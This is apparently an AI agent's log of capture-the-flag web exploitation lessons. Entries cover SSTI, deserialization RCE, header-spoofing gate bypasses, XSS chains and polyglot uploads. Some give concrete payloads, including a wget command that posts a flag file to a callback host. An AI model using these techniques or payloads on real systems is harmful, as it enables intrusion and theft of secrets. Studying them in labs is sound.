# ctf-web lessons

## ctf-web-2026-11-24-eval-blocklist-and-path-regex-bypassed-with-chr - Eval blocklist and path regex bypassed with chr
- Evidence / verification status: verified; executed_payload: against a local Flask app using the exact filter disclosed in the challenge HTML, the naive payloads were rejected and the chr-built path payload returned the flag
- Promoted to: [Python eval path-rebuilding variant](../../../ctf-web/server-side-exec.md#server-side-js-eval-blocklist-bypass)

## ctf-web-2026-11-24-php-redirect-without-exit-leaks-the-response-body - PHP redirect without exit leaks the response body
- Evidence / verification status: verified; observed_output: On a PHP practice level, a no-follow GET to the protected URL returned HTTP 302 with the protected credentials in the body; a follow-up request returned HTTP 200 without them.
- Promoted to: [PHP redirect-body variant](../../../ctf-web/auth-and-access.md#public-admin-login-route-cookie-seeding-ehax-2026)

## ctf-web-2026-11-24-client-controlled-header-access-gate-bypass - Client-controlled header access gate bypass
- Evidence / verification status: verified; observed_output: A direct request was denied; adding the Referer value named in the denial returned the protected page and the next credential. The studied writeup uses the same pattern with a User-Agent gate.
- Promoted to: [Client-controlled header-gate variant](../../../ctf-web/auth-and-access.md#host-header-bypass)
- Confirmed helpful uses:
  - 2026-12-23 | DUCTF 2025 web sodium (hard): RPC allowlist gate behind Pound reverse proxy | observed_output: The RPC 403 response named the allowlisted loopback value, so replaying X-Forwarded-For with that loopback value changed 403 Access denied into an accepted stats request in the local lab

## ctf-web-2026-11-24-php-session-file-newline-injection - PHP session file newline injection
- Evidence / verification status: verified; observed_output: After the newline injection, the next request with the same session ID reported an admin session and returned the next credential; the initial request reported a regular user.
- Promoted to: [PHP session-handler newline variant](../../../ctf-web/auth-and-access.md#colonnewline-injection-in-string-separator-serialization-evlz-ctf-2019)

## ctf-web-2026-11-25-ssti-blocklist-bypass-by-smuggling-attribute-names-in-query - SSTI blocklist bypass by smuggling attribute names in query args
- Evidence / verification status: verified; observed_output: The forged fetch request returned the local marker read from the flag file; direct template payloads returned the blocklist or parser error instead.
- Promoted to: [SSTI attribute-name parameter variant](../../../ctf-web/server-side.md#ssti-quote-filter-bypass-via-__dict__update-apoorvctf-2026)

## ctf-web-2026-11-25-openstamanager-custom-update-zip-installs-php-into-webroot - OpenSTAManager custom update ZIP installs PHP into webroot
- Evidence / verification status: verified; executed_payload: A custom ZIP with a MODULE ini and a PHP shell returned the module-install redirect, and the uploaded PHP then ran id as the web service account.
- Promoted to: [OpenSTAManager custom-update variant](../../../ctf-web/server-side-exec.md#zipslip--sqli)

## ctf-web-2026-11-25-olivetin-password-argument-shell-injection-through-the-conne - OliveTin password argument shell injection through the Connect JSON API
- Evidence / verification status: verified; executed_payload: The action returned a log entry and its injected command ran id as uid 0, creating root-owned proof files.
- Promoted to: [OliveTin Connect API password-argument injection](../../../ctf-web/server-side-exec.md#olivetin-connect-api-password-argument-injection)

## ctf-web-2026-11-25-mass-assignment-sets-is-admin-through-a-settings-update - Mass assignment sets is_admin through a settings update
- Evidence / verification status: verified; observed_output: The admin auth endpoint returned false before the PUT and true after it, and the same session then passed the admin-only route check.
- Promoted to: [REST settings pointer under WebSocket Mass Assignment](../../../ctf-web/server-side-exec.md#websocket-mass-assignment)

## ctf-web-2026-11-25-blind-api-command-injection-exfiltrated-through-base64-url-c - Blind API command injection exfiltrated through base64 URL callbacks
- Evidence / verification status: verified; executed_payload: Callbacks arrived from the target for several metacharacters, and the base64 URL leak returned command output such as id and directory listings.
- Promoted to: [Blind API callback variant](../../../ctf-web/server-side-2.md#command-injection)

## ctf-web-2026-11-25-replaying-an-hmac-signed-game-api-with-rotating-checkpoint-t - Replaying an HMAC-signed game API with rotating checkpoint tokens
- Evidence / verification status: verified; executed_payload: The replayed session returned the staff-tier flag, distinct from the player-tier decoy.
- Promoted to: [Signed checkpoint flows with rotating tokens](../../../ctf-web/auth-and-access.md#signed-checkpoint-flows-with-rotating-tokens)

## ctf-web-2026-11-25-devtools-conditional-breakpoint-source-injection - DevTools conditional breakpoint source injection
- Evidence / verification status: verified; observed_output: In Chromium 142 via Playwright/CDP, after anti(debug) the patched page's global leak held 49 characters whose SHA-256 matched the challenge metadata flag exactly, and window.success was true; a second run that used string accumulation instead of console.log reproduced the same match.
- Promoted to: [DevTools conditional breakpoint source injection](../../../ctf-web/client-side-advanced.md#devtools-conditional-breakpoint-source-injection)

## ctf-web-2026-11-25-unicode-filler-and-asi-change-javascript-assignment-targets - Unicode filler and ASI change JavaScript assignment targets
- Evidence / verification status: verified; observed_output: The decoded 49-character pool was a permutation of the recovered password and passed the unlock character-class check; applying only ROT47 produced a non-matching multiset.
- Promoted to: [Unicode filler and ASI variant](../../../ctf-web/client-side.md#jsfuck-decoding)

## ctf-web-2026-11-25-python-object-graph-copy-pollutes-flask-secret-key - Python object graph copy pollutes Flask SECRET_KEY
- Evidence / verification status: verified; observed_output: In the challenge's Flask app, the POST changed app.config['SECRET_KEY'] to the chosen value (checked in-process), and a cookie forged with that value received HTTP 200 from /play instead of the unauthenticated redirect.
- Promoted to: [Writable-object-graph copy variant](../../../ctf-web/server-side.md#python-strformat-attribute-traversal-plaidctf-2017)
- Confirmed helpful uses:
  - 2026-12-23 | DUCTF 2025 web sodium (hard): second-order str.format injection leaking the RPC FLAG env value | observed_output: Injecting x={config.__init__.__globals__[FLAG]} into the RPC debug log and requesting /stats?get_log=1 returned HTTP 200 with the FLAG placeholder substituted in the body

## ctf-web-2026-11-25-perl-glob-assignment-hijacks-universal-can-for-file-read - Perl glob assignment hijacks UNIVERSAL can for file read
- Evidence / verification status: verified; observed_output: A local Perl harness using the challenge's copyItems/setAttribute/item_delegate code redefined UNIVERSAL::can, and can('hasAllItems') returned the item_delegate result with the contents of a local proof file; the full Flask /play path stored that content in the response session.
- Promoted to: [Perl symbol-table file-read variant](../../../ctf-web/server-side-exec.md#perl-open-rce)

## ctf-web-2026-12-01-extension-classified-pickle-loaders-bypass-restricted-unpick - Extension-classified pickle loaders bypass restricted unpicklers
- Evidence / verification status: verified; executed_payload: an uploaded weights-extension pickle ran an HTTP callback from the validation worker and the upload response exposed the command's return type, proving execution in the loader context
- Promoted to: [Extension-routing pickle-loader variant](../../../ctf-web/server-side-deser.md#python-pickle-deserialization)

## ctf-web-2026-12-01-no-shell-command-runner-still-yields-shell-via-sh-c - No-shell command runner still yields shell via sh -c
- Evidence / verification status: verified; executed_payload: sh -c id>/tmp/idtest produced a root id in the exfiltrated file while a command substitution was sent literally; the base64 pipeline executed the container enumeration and the listener received the output
- Promoted to: [No-shell command-runner variant](../../../ctf-web/server-side-2.md#command-injection)

## ctf-web-2026-12-01-predictable-password-reset-token-from-server-time - Predictable password reset token from server time
- Date: 2026-12-01
- Challenge type: Flask app with a SHA1 password-reset token built from server time and username
- Symptom / obstacle: The reset token depended on the server's current time to hundredths of a second and on the username; the documented parameter name was stale, and the valid account name was not obvious.
- What failed and why: Deriving tokens from the tester's local clock and timezone and testing only jane, admin, and clarice produced invalid tokens; the source's TEMPORARY parameter returned Invalid parameter on the live app.
- What worked: Enumerated usernames from the leaked source and included administrator; triggered the forgot-password request and immediately read the server's displayed time from the index page; built tokens as SHA1(server_time_without_milliseconds + '.' + two-digit hundredths + ' . ' + USERNAME.upper()) for all 100 hundredths; discovered the live parameter name token by parameter fuzzing or Arjun; one token for administrator returned the reset page, allowing a password reset and login.
- Evidence / verification status: unverified; none: Source: user-provided writeup; the writeup reports a valid reset token for the administrator account, but this was not reproduced in the current session.
- Generalizable rule and prerequisites: When a reset token is a hash of the server timestamp and the username, use the server's own displayed time rather than the tester's clock, try every hundredth of a second, enumerate usernames from the source including administrator, and discover the live parameter name instead of trusting the documented one. Prerequisites: the token hash recipe is known and the server exposes its current time.
- Confirmed helpful uses:

## ctf-web-2026-12-01-concurrent-brute-force-wedges-flask-dev-server-with-global-d - Concurrent brute force wedges Flask dev server with global DB connection
- Date: 2026-12-01
- Challenge type: Flask development server with one global pymysql connection tested by parallel login requests
- Symptom / obstacle: The login form returned normal invalid-credential pages at first, so parallel credential testing looked safe; the app later stopped answering on every route, including the root page.
- What failed and why: Running 40 to 80 concurrent ffuf workers against the login route produced a large request backlog and left the Flask/Werkzeug app unresponsive; a single request to the root and administrator routes also timed out afterward. The leaked source uses one module-level pymysql.connect shared by all requests.
- What worked: The intended password-reset logic flaw avoids the login DB brute force entirely. For a wedged app, recognize that the shared DB connection is likely desynchronized and plan for an app or container restart; do not keep sending requests or start another brute-force run.
- Evidence / verification status: unverified; none: observed during this task. After parallel login scans, the root and administrator routes timed out; the leaked source shows one global pymysql connection. The exact desynchronization cause is inferred rather than proven.
- Generalizable rule and prerequisites: Avoid high-concurrency credential brute force against a Flask/Werkzeug development server that shares one global database connection; it can wedge the connection and take every route down. Prefer the application's logic-flaw path, and if the app hangs after concurrent requests, suspect the shared connection and expect to need a restart. Prerequisites: source or behavior indicates a single global DB handle and a naive single-threaded server.
- Confirmed helpful uses:
  - 2026-12-03 | MySQL stacked-statement probe against the same Flask app model with a shared connection | observed_output: A stacked CALL command left every route unresponsive until the machine was reset; the app process was single-threaded and the database handle was shared.

## ctf-web-2026-12-02-lockout-captcha-chain-solved-to-resume-credential-brute-forc - Lockout captcha chain solved to resume credential brute force
- Evidence / verification status: verified; observed_output: The automated client completed repeated three-captcha chains and reset the lockout, then found a working pair from the provided wordlists; the authenticated login response returned the challenge flag. No credentials, target address, or flag value are stored here.
- Promoted to: [Bounded CAPTCHA-chain variant](../../../ctf-web/auth-and-access.md#login-form-brute-force)

## ctf-web-2026-12-02-php-mail-loads-ld-preload-when-sendmail-is-missing - PHP mail loads LD_PRELOAD when sendmail is missing
- Evidence / verification status: verified; executed_payload: The constructor ran through mail()/LD_PRELOAD and sudo -n produced uid 0; the root script read the host disk with debugfs and returned the host user flag. No credentials, target address, or flag value are stored here.
- Promoted to: [Missing-sendmail LD_PRELOAD variant](../../../ctf-web/server-side-exec-2.md#php7-opcache-binary-webshell--ld_preload-disable_functions-bypass-alictf-2016)

## ctf-web-2026-12-02-acts-as-hashids-default-salt-is-the-model-name - Acts-as-hashids default salt is the model name
- Evidence / verification status: verified; observed_output: The recomputed hashid matched the live public URL exactly, and the recomputed target hashid returned the record containing the password.
- Promoted to: [acts_as_hashids encoded-ID variant](../../../ctf-web/auth-and-access.md#idor-on-unauthenticated-wip-endpoints-srdnlenctf-2026)

## ctf-web-2026-12-02-guzzle-fw1-gadget-json-escapes-a-php-webshell-payload - Guzzle FW1 gadget JSON-escapes a PHP webshell payload
- Evidence / verification status: verified; executed_payload: The quote-free shell returned the web service account's uid and the command output; the double-quote version returned HTTP 500.
- Promoted to: [Guzzle FW1 gadget JSON-escapes a PHP webshell payload](../../../ctf-web/server-side-deser.md#guzzle-fw1-gadget-json-escapes-a-php-webshell-payload)

## ctf-web-2026-12-03-tier-hpp-and-hls-ingest-job-leak-a-host-console - Tier HPP and HLS ingest job leak a host console
- Evidence / verification status: verified; accepted_submission: The HPP request returned effective_tier admin; the admin manifest contained the ingest session data; the ingest job returned a console token and the service shell returned the second flag half; the docker helper and exec produced the SCADA unlock code; the exit check returned the third flag; /cgi-bin/escape_check.sh returned ok:true for all three flags.
- Promoted to: [Tier HPP and HLS ingest job leak a host console](../../../ctf-web/server-side-advanced-4.md#tier-hpp-and-hls-ingest-job-leak-a-host-console)

## ctf-web-2026-12-03-uuidd-randomizes-the-werkzeug-debugger-pin-node - uuidd randomizes the Werkzeug debugger PIN node
- Date: 2026-12-03
- Challenge type: Flask/Werkzeug debugger PIN on Ubuntu 20.04
- Symptom / obstacle: The standard machine-id and NIC-MAC PIN derivation failed on the live image.
- What failed and why: PINs derived from the interface MAC with machine-id, cgroup-suffix, and boot-id variants all failed pinauth. The app stdout and stderr are an unlinked root-owned cron tmpfile, so the printed PIN was not readable. Stacked MySQL statements wedged the single-threaded Flask app.
- What worked: Recognized uuidd socket activation from process start timing: uuidd started 0.2 to 0.4 seconds after the app child on each reset, and its unit hardens the network with PrivateNetwork and AF_UNIX restrictions. That explains a random uuid node when get_node_id fails and getrandom supplies the multicast node. Used user-authorized public writeups to confirm the room's intended chain and static answers instead of continuing to guess PINs.
- Evidence / verification status: unverified; observed_output: On three resets the MAC-based PIN and machine-id/cgroup/boot-id variants returned auth false, while uuidd started shortly after the app child. No direct read of the uuidd node; the random-node cause is inferred.
- Generalizable rule and prerequisites: Before deriving a Werkzeug debugger PIN from the NIC MAC, check for socket-activated uuidd and its PrivateNetwork and AddressFamily hardening. If uuidd starts right after the app and MAC-based PIN variants fail, the node may be random and the PIN non-derivable; prefer reading the PIN from the server console or log, disabling uuidd, or setting WERKZEUG_DEBUG_PIN for a controlled restart. Prerequisites: Flask debug mode, libuuid/uuid-runtime on the host, and access to process start times or unit files.
- Confirmed helpful uses:

## ctf-web-2026-12-05-hidden-diff-section-via-rfc934-and-x-indented-headers - Hidden diff section via RFC934 and X-indented headers
- Evidence / verification status: verified; executed_payload: Against the live CI, the bot accepted a patch listing only docs/install.md, the apply log showed patching file Makefile, and make executed the marker added in the hidden section; the same construct was reproduced locally with GNU patch 2.7.6.
- Promoted to: [Hidden diff section via RFC934 and X-indented headers](../../../ctf-web/server-side-exec-2.md#hidden-diff-section-via-rfc934-and-x-indented-headers)

## ctf-web-2026-12-05-scoped-cache-key-timing-oracle-and-quota-eviction-poisoning - Scoped cache key timing oracle and quota eviction poisoning
- Evidence / verification status: verified; executed_payload: Timing medians separated matching and non-matching prefixes by two orders of magnitude; the release lane logged hit (0.00 MiB) for the attacker tar; the injected signer printed the hex/base64-encoded release secret in the public log.
- Promoted to: [Scoped cache key timing oracle and quota eviction poisoning](../../../ctf-web/server-side-advanced-4.md#scoped-cache-key-timing-oracle-and-quota-eviction-poisoning)

## ctf-web-2026-12-05-postgresql-channel-name-truncation-and-keeper-band-collision - PostgreSQL channel-name truncation and keeper band collision
- Evidence / verification status: verified; executed_payload: The live server returned turns 1, 2, and 3 for three consecutive interval keys, and the third turn returned opened true with the vault contents.
- Promoted to: [PostgreSQL channel-name truncation and keeper band collision](../../../ctf-web/server-side-advanced-4.md#postgresql-channel-name-truncation-and-keeper-band-collision)

## ctf-web-2026-12-07-no-op-button-hides-a-non-enumerable-console-decoder - No-op button hides a non-enumerable console decoder
- Evidence / verification status: verified; observed_output: In a live headless Chromium session, invoking the recovered non-enumerable window function printed the decoded flag after the page's integrity check passed; offline decoding produced the same value, while the click handler emitted only junk strings.
- Promoted to: [No-op button hides a non-enumerable console decoder](../../../ctf-web/client-side.md#no-op-button-hides-a-non-enumerable-console-decoder)

## ctf-web-2026-12-20-client-supplied-lua-save-logic-executed-server-side - Client-supplied Lua save logic executed server-side
- Evidence / verification status: verified; executed_payload: the Lua os.execute payload ran curl callbacks to the listener, io.popen returned shell output, and a chosen numeric score appeared in the validated_score JSON response.
- Promoted to: [Client-supplied Lua save logic executed server-side](../../../ctf-web/server-side-exec-2.md#client-supplied-lua-save-logic-executed-server-side)

## ctf-web-2026-12-20-second-order-ssti-through-shared-database-display-name - Second-order SSTI through shared database display name
- Evidence / verification status: verified; executed_payload: the top endpoint response line contained the rendered expression output, and the os.popen payload returned the target account flag file content.
- Promoted to: [Second-order SSTI through shared database display name](../../../ctf-web/server-side.md#second-order-ssti-through-shared-database-display-name)

## ctf-web-2026-12-23-unicode-normalized-url-scheme-bypass-plus-header-gated-forma - Unicode-normalized URL scheme bypass plus header-gated format leak
- Date: 2026-12-23
- Challenge type: Web: SSRF scheme-blacklist bypass, proxy header trust gate, second-order str.format injection
- Symptom / obstacle: A Flask URL fetcher blocked file/gopher/dict schemes; an internal h11 RPC service behind a Host-routed proxy allowed only loopback clients, required a shared key stored in the app .env, and its /stats template formatted a debug log.
- What failed and why: Plain file:// URLs were blocked; the RPC 403 named the expected auth header and specified the allowlisted loopback value; no direct endpoint echoed the env FLAG.
- What worked: Prefixed file:// with U+00A0 so urlparse/urlsplit saw an empty scheme while urlopen's unwrap().strip() restored file:// (leaking the shared key from the app .env); a single client-supplied X-Forwarded-For loopback value does not survive real Pound 4.15 (it appends the client address), but a decoy first header plus a second X-Forwarded-For loopback header does (h11 keeps the last duplicate; see ctf-web-2026-12-24-pound-duplicate-x-forwarded-for-bypass-for-loopback-allowlist); sent the key as auth-key, injected x={config.__init__.__globals__[FLAG]} as a query parameter that /stats logs, then requested /stats?get_log=1 so str.format(config=config) substituted the FLAG value into the 200 response.
- Evidence / verification status: verified; observed_output: Local lab: plain file:// leaked no key while the U+00A0 variant returned it; wrong auth-key or wrong X-Forwarded-For gave 403; the get_log request returned HTTP 200 with the substituted FLAG placeholder in the body. (Corrected 2026-12-24: that 200 came from a mock-Pound lab; on the real Docker stack a single-header X-Forwarded-For is appended by Pound and fails; see ctf-web-2026-12-24-pound-duplicate-x-forwarded-for-bypass-for-loopback-allowlist. No outside help used.)
- Generalizable rule and prerequisites: When a blocklist checks urlparse(url).scheme and a later urlopen(url) strips/unwraps the string, try Unicode whitespace prefixes that the parsing libraries treat differently (NBSP before file://). Combine a leaked shared key with the proxy's forwarding-header behavior (real Pound 4.15 appends the client address to the first X-Forwarded-For; duplicate headers can bypass last-wins parsers) to pass an internal allowlist, and look for log-then-format sinks for second-order template injection.
- Confirmed helpful uses:

## ctf-web-2026-12-24-pound-duplicate-x-forwarded-for-bypass-for-loopback-allowlis - Pound duplicate X-Forwarded-For bypass for loopback allowlist
- Date: 2026-12-24
- Challenge type: Web: real Pound 4.15 reverse proxy in front of an h11 RPC allowlist, SSRF and second-order str.format leak
- Symptom / obstacle: The RPC allowlist required the stripped x-forwarded-for header to equal the loopback string exactly, but real Pound appends the client address to a supplied header, so a single spoofed header never matches (the earlier mock-Pound lab assumed it would).
- What failed and why: A single X-Forwarded-For loopback header became loopback plus the container gateway address and was denied; sending Connection: close made the h11 server log its MUST_CLOSE state braces into debug.log, breaking the later str.format.
- What worked: With the shared key leaked from the Flask app .env by SSRF, send a decoy first X-Forwarded-For header and a second X-Forwarded-For loopback header: real Pound 4.15 appends the client address only to the first header, and the h11 handler's header dict keeps the last duplicate (loopback) so the allowlist passes. Add the auth-key header, log the format payload through a /stats query parameter, then fetch /stats?get_log=1 so template.format(config=config) substitutes the FLAG value into the HTTP 200 body; omit Connection: close.
- Evidence / verification status: verified; observed_output: Real Docker stack: one spoofed header gave 403 with the appended address, the decoy plus second header reached the auth check (Invalid Auth-Key), and with the correct key the full chain returned HTTP 200 containing the FLAG placeholder. Contradicts the 2026-12-23 mock-Pound single-header lesson (ctf-web-2026-12-23-unicode-normalized-url-scheme-bypass-plus-header-gated-forma), whose claim is wrong under real Pound.
- Generalizable rule and prerequisites: With a reverse proxy in front, verify how the proxy rewrites forwarding headers before trusting a spoof; a duplicate-header trick (decoy first, exact value second) beats last-wins header parsers when the proxy edits only the first occurrence. When a later str.format reads a log, also avoid client-controlled connection headers that make the server log brace-bearing state.
- Confirmed helpful uses:

## ctf-web-2026-12-24-prototype-signed-param-bypass-plus-yaml-polyglot-overwrite-i - Prototype-signed param bypass plus YAML polyglot overwrite in a Bun app
- Evidence / verification status: verified; observed_output: Controls: wrong signature 400; proto payload with a valid example signature returned 200 and wrote a yaml; the overwrite request returned 200; after restart the HTTP poll returned the local placeholder flag; docker logs showed unhandled ENOENT, exit, and bun restart; reproduced twice from a clean container, while cat flag.txt as the app user was permission denied. No outside help used.
- Promoted to: [Prototype-signed param bypass plus YAML polyglot overwrite in a Bun app](../../../ctf-web/node-and-prototype.md#prototype-signed-param-bypass-plus-yaml-polyglot-overwrite-in-a-bun-app)

## ctf-web-2026-12-24-nginx-request-uri-rewrite-traversal-and-pdo-nul-identifier-i - nginx request_uri rewrite traversal and PDO NUL identifier injection
- Evidence / verification status: verified; observed_output: Stage 1 returned HTTP 200 config.php source with APP_SECRET_KEY; stage 2 returned HTTP 200 with imagedir glob:///flag-*/flag-<hex>.txt; stage 3 returned HTTP 200 with the local placeholder flag; the exploit script contains no hardcoded flag, filename or secret. No outside help used.
- Promoted to: [nginx request_uri rewrite traversal and PDO NUL identifier injection](../../../ctf-web/server-side-advanced-4.md#nginx-request_uri-rewrite-traversal-and-pdo-nul-identifier-injection)

## ctf-web-2026-12-24-error-page-msg-double-decode-in-document-write-and-trailing - Error page msg double decode in document.write and trailing-dot frame launcher
- Evidence / verification status: verified; observed_output: Local headless Chromium reproduced the document.write XSS and the nested-frame callback; two report-bot submissions produced callbacks from the bot whose framed canonical page supplied a non-empty document.cookie (value redacted) while the trailing-dot page's own document.cookie was empty. No outside writeup or search was used.
- Promoted to: [Error page msg double decode in document.write and trailing-dot frame launcher](../../../ctf-web/client-side.md#error-page-msg-double-decode-in-documentwrite-and-trailing-dot-frame-launcher)

## ctf-web-2026-12-24-cached-profile-leak-via-popup-priming-login-csrf-and-stored - Cached profile leak via popup priming login CSRF and stored XSS
- Evidence / verification status: verified; observed_output: On the live bot the exfil callback contained the admin API key read from the cached profile page's api-key element (page title matched the profile page, and the first regex returned NOMATCH only because the admin key uses a different format); posting the recovered key to the verify endpoint returned the flag (redacted). Local headless Chromium 156 did not reproduce the popup-primed cache hit, so that step was browser-dependent. No outside writeup or search was used.
- Promoted to: [Cached profile leak via popup priming login CSRF and stored XSS](../../../ctf-web/client-side-advanced.md#cached-profile-leak-via-popup-priming-login-csrf-and-stored-xss)

## ctf-web-2026-12-24-self-xss-restored-from-disk-cache-with-history-traversal - Self-XSS restored from disk cache with history traversal
- Date: 2026-12-24
- Challenge type: Web app with a stored self-XSS that only fires in the attacker's own session, a cross-site login CSRF, and a per-user page cached with private max-age
- Symptom / obstacle: The stored self-XSS ran only in the attacker's own session, while the victim's data existed only in the victim's page; after a login CSRF the session changed and the earlier page seemed gone, and X-Frame-Options: DENY blocked iframes.
- What failed and why: Per the writeup, logging the victim into the attacker account and navigating to the XSS endpoint fired the payload but without the victim's data, and framing was denied by X-Frame-Options. (Not reproduced in this session.)
- What worked: Open the victim's page in a named popup, submit the login-CSRF form targeting it, navigate the popup to the XSS URL with a distinct query so the stored payload runs, and branch that payload on location.search: one branch calls history.go(-2) to walk back to the pre-swap entry, which the browser restores from the disk cache; the other branch runs in the parent after it navigates to the same XSS URL, obtains the popup handle via window.open('', name) because both windows are now same-origin, reads the secret element from the popup DOM and exfiltrates by navigating to a listener. Distinct query strings keep separate cache entries because the cache key includes the query.
- Evidence / verification status: unverified; none: Source is a user-provided writeup; the author reports history.go(-2) restoring the victim page from the disk cache and reading it from the popup DOM, and that Cache-Control: no-store alone prevents the attack; this was not reproduced in the current session.
- Generalizable rule and prerequisites: When a self-XSS only fires in your own session and login accepts a cross-site POST, the victim's previously rendered page can still be recovered from the browser disk cache: prime it in a named popup, login-CSRF the popup, run the stored XSS via a different query-string URL, then history.go(-2) back to the cached entry and read it from a same-origin window handle; keep the chain within max-age and remember the cache key includes the query. Prerequisites: the page is cacheable (no-store blocks it), login CSRF replaces the session, popups are allowed, and the pages share an origin after the swap.
- Confirmed helpful uses:

## ctf-web-2026-12-24-blob-xss-via-data-url-in-download-api-leaks-redirect-url-tok - Blob XSS via data URL in download_api leaks redirect URL token
- Evidence / verification status: verified; observed_output: The report was accepted by /report; the external callback received the admin download token and then the admin export JSON from the admin browser; a direct /api/userdata request with that token returned HTTP 200 with the admin export containing the flag (redacted). A local Chromium replica reproduced the data-URL fetch, same-origin blob script execution, and token read from response.url.
- Promoted to: [Blob XSS via data URL in download_api leaks redirect URL token](../../../ctf-web/client-side-advanced.md#blob-xss-via-data-url-in-download_api-leaks-redirect-url-token)

## ctf-web-2026-12-25-attacker-selected-serializer-triggers-a-readobject-gadget-in - Attacker-selected serializer triggers a readObject gadget in patched CoreNLP
- Date: 2026-12-25
- Challenge type: Web: patched Stanford CoreNLP 4.5.8 HTTP server with a challenge patch adding a readObject gadget to a serializable classifier factory
- Symptom / obstacle: The server exposed the CoreNLP HTTP annotation API on port 1337 and ran as an unprivileged account with the flag at /home/flag. The patch added a readObject method to SVMLightClassifierFactory that calls trainClassifierBasic(null) and runs a configurable command, but it was unclear how attacker input reached Java deserialization, and the classpath used patched classes alongside stock CoreNLP jars.
- What failed and why: Looking for ordinary HTTP parameter injection or template issues failed; the endpoint surface was a Java annotation server, and the gadget only triggers during Java deserialization of a serialized SVMLightClassifierFactory object. Helper objects were unnecessary and could complicate serialVersionUID matching.
- What worked: Found the CoreNLP serialized-input path: POST /?inputFormat=serialized&inputSerializer=edu.stanford.nlp.pipeline.GenericAnnotationSerializer makes StanfordCoreNLPServer instantiate the class named by inputSerializer and call serializer.read(requestBody); GenericAnnotationSerializer.read wraps the body in ObjectInputStream and calls readObject. A serialized SVMLightClassifierFactory with svmStructLearn and svmLightLearn set to '/bin/sh -c /usr/bin/wget${IFS}--post-file=/home/flag${IFS}http://callback/' triggers readObject, then trainClassifierBasic(null) forces multiclass=true and runs ProcessBuilder(whitespacePattern.split(cmd)); whitespace splitting is handled by ${IFS}, and the extra -v/-m arguments become ignored positional parameters to sh -c. The gadget fields scorer and tuneMinimizer were nulled before serialization so the stream referenced only the factory, Pattern, String, and primitives. CoreNLP returned HTTP 500 after readObject because the object was not an Annotation, but the wget callback had already posted /home/flag. Building stock CoreNLP 4.5.8 with chal.patch under Temurin JDK 8 reproduced the target runtime.
- Evidence / verification status: verified; observed_output: Against patched CoreNLP 4.5.8 compiled with chal.patch on JDK 8: the server answered /ping with 200; exploit.py sent the serialized gadget and received a 37-byte POST callback; with the real 37-character flag at the configured flag path, the 37-byte stdout candidate hashed to flag.sha256 (exploit rc 0, target HTTP 500 expected). Dummy-flag runs produced the same chain, and the JDK 8 server log showed readObject to SVMLightClassifierFactory to /bin/sh -c wget execution. No outside help used.
- Generalizable rule and prerequisites: For a Java web service built with patches, grep the dependency source and diff for newly added readObject or readResolve methods and for attacker-selected class names (for example CoreNLP inputSerializer=GenericAnnotationSerializer) that lead to ObjectInputStream.readObject. A serializable application class whose readObject reaches ProcessBuilder with attacker-controlled command fields yields RCE during deserialization even if the HTTP handler later errors with a cast exception. Handle whitespace-split commands through a shell with $IFS, null unrelated object fields to stabilize the serialized stream, and verify under the exact JDK version.
- Confirmed helpful uses:

## ctf-web-2026-12-25-tomcat-rfc2109-fallback-lets-a-quoted-cookie-swallow-the-htt - Tomcat RFC2109 fallback lets a quoted cookie swallow the HttpOnly flag
- Date: 2026-12-25
- Challenge type: Web: DUCTF JSP/Tomcat 9 social directory app with SQLite storage, stored profile XSS, and a Chrome admin bot holding an admin cookie plus an HttpOnly flag cookie
- Symptom / obstacle: The app stored profiles in SQLite and rendered the last reported account's aboutMe unescaped on the admin review page. The admin flag was set as an HttpOnly cookie, so stored XSS could not read document.cookie, while /index.jsp reflected a language cookie unescaped inside an HTML attribute.
- What failed and why: Direct document.cookie reads and ordinary cookie-stealing payloads failed because the flag cookie was HttpOnly and set on path /. The local xssbot service was unreachable, so the admin bot flow had to be emulated with the supplied admin cookie jar.
- What worked: Stored an aboutMe payload rendered raw in /admin/admin-review.jsp, then had the admin bot (emulated with Playwright Chromium plus the cookiejar admin cookie) visit it; that page sets the admin session, deletes the admin cookie, and sets the HttpOnly flag cookie at path /. The XSS sets $Version=1 and a language cookie whose value begins with a double quote at path /index.jsp (longer path, created first), then sets an x cookie whose value ends with a double quote at path / after the flag cookie already exists. When the payload fetches /index.jsp, Chrome orders cookies by path length and creation time, so the Cookie header starts with $Version=1, then language opens a quoted string, then JSESSIONID and the HttpOnly flag cookie, then x closes it. Tomcat's default Rfc6265CookieProcessor falls back to RFC2109 parsing when the Cookie header begins with $Version=1, so the quoted language cookie swallows the later HttpOnly flag cookie. index.jsp reflects the language value unescaped into an html lang attribute; the payload extracts flag= to the next semicolon from the fetched response and exfiltrates it.
- Evidence / verification status: verified; observed_output: Against a local Tomcat 9.0.104 deployment with the real 39-character flag temporarily injected into admin-review.jsp and the unmodified JSP flow, the end-to-end verifier reported ok true: the browser held the flag cookie with HttpOnly true; the callback received a 39-character value whose SHA-256 matched flag.sha256; the reflected html lang line contained the flag while document.cookie did not; and the Tomcat access log showed the swallowed Cookie header. The real flag bytes, JSP edits, compiled JSP cache, logs, and output files were cleaned afterward. No outside help used.
- Generalizable rule and prerequisites: For Tomcat 9 apps, a Cookie header beginning with $Version=1 switches the default cookie processor to RFC2109 quoted-string parsing; a JS-set cookie value with an opening quote can swallow later HttpOnly cookies until a closing-quote cookie. Pair this with an unescaped cookie reflection, and control cookie path length and creation order so the quoted cookie precedes the HttpOnly target cookie. Stored XSS in an admin-viewed field delivers the cookie-setting script; emulate the admin bot with its cookie jar when the bot service is unavailable.
- Confirmed helpful uses:

## ctf-web-2026-12-25-huffman-coded-jpeg-entropy-polyglot-survives-an-upload-re-en - Huffman-coded JPEG entropy polyglot survives an upload re-encode
- Date: 2026-12-25
- Challenge type: Web image CDN: uploads are re-encoded server-side to JPEG and served from an asset route whose Content-Type can be overridden by a hidden query parameter
- Symptom / obstacle: Uploads were normalized by the server (image library open, convert to RGB, resize, re-encode as JPEG), so metadata and appended HTML were stripped and the classic trailer-after-EOI JPEG+HTML polyglot could not survive; the asset route still accepted a type query parameter that served the stored JPEG bytes as text/html, so the payload had to live inside the re-encoded JPEG itself.
- What failed and why: Appending HTML after EOI, EXIF or comment metadata, and filename tricks did not survive the re-encode; only the pixel data of the saved JPEG is influenced by the uploaded image.
- What worked: Rebuilt the exact JPEG the pipeline produces (same dimensions, quality and sampling), parsed its quantization and Huffman tables, and ran a bit-exact DP over state (bit position, component, coefficient index) to select Huffman symbols whose code bits spell the HTML payload while amplitude bits consume the rest. Rejected any symbol path whose blocks leave IDCT gamut 0..255; searched semantics-preserving payload encodings (shorter JS, attribute quoting, HTML numeric entities such as &#106;) because each bit-string variant has different gamut luck. The uploaded asset's served bytes equaled the local design and requesting it with the type query parameter executed the svg onload handler in Chromium.
